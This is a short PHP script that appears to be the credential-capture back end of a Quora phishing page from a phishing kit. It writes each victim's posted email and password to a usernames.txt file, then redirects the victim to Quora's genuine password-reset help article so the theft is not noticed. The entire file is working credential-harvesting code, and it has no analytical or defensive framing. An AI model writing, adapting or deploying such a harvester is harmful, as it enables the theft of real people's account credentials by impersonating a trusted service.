<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Quora Username: " . $_POST['email'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://help.quora.com/hc/en-us/articles/115004232866-How-do-I-change-or-reset-my-password-on-Quora-');
exit();
?>